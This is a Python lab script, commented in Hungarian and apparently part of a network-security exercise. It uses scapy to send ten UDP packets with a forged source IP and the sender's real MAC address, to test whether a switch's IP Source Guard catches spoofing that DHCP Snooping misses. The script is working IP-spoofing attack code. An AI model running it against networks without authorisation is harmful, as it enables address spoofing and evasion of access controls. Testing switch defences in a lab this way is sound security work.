#!/usr/bin/env python3
r"""Hamis forrás-IP-jű csomagok injektálása.
Fontos: a keret a támadó VALÓDI MAC-jét hordozza, de hamis forrás-IP-t —
a DHCP Snooping önmagában nem fogja meg, csak az IP Source Guard.

Futtatás (Linux/macOS): sudo python attacker/ip_spoof.py eth0 172.16.10.50 [dst]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\ip_spoof.py "Ethernet" 172.16.10.50 [dst]
"""
import sys, time
from scapy.all import Ether, IP, UDP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    spoofed = sys.argv[2] if len(sys.argv) > 2 else "172.16.10.50"
    dst = sys.argv[3] if len(sys.argv) > 3 else "172.16.10.1"
    conf.iface = iface
    att_mac = mac_of(iface)
    pkt = (Ether(src=att_mac, dst="ff:ff:ff:ff:ff:ff") /
           IP(src=spoofed, dst=dst, ttl=64) / UDP(sport=44444, dport=53))
    print(f"[*] Spoofolt csomagok: forrás-IP={spoofed}, valós MAC={att_mac}")
    for _ in range(10):
        sendp(pkt, verbose=0, iface=iface)
        time.sleep(0.2)
    print(f"[!] 10 csomag elküldve. Nézd: 'show ip verify source' — a DHCP snooping "
          f"binding-táblában NEM szerepelhet a {spoofed} cím.")

if __name__ == "__main__":
    main()
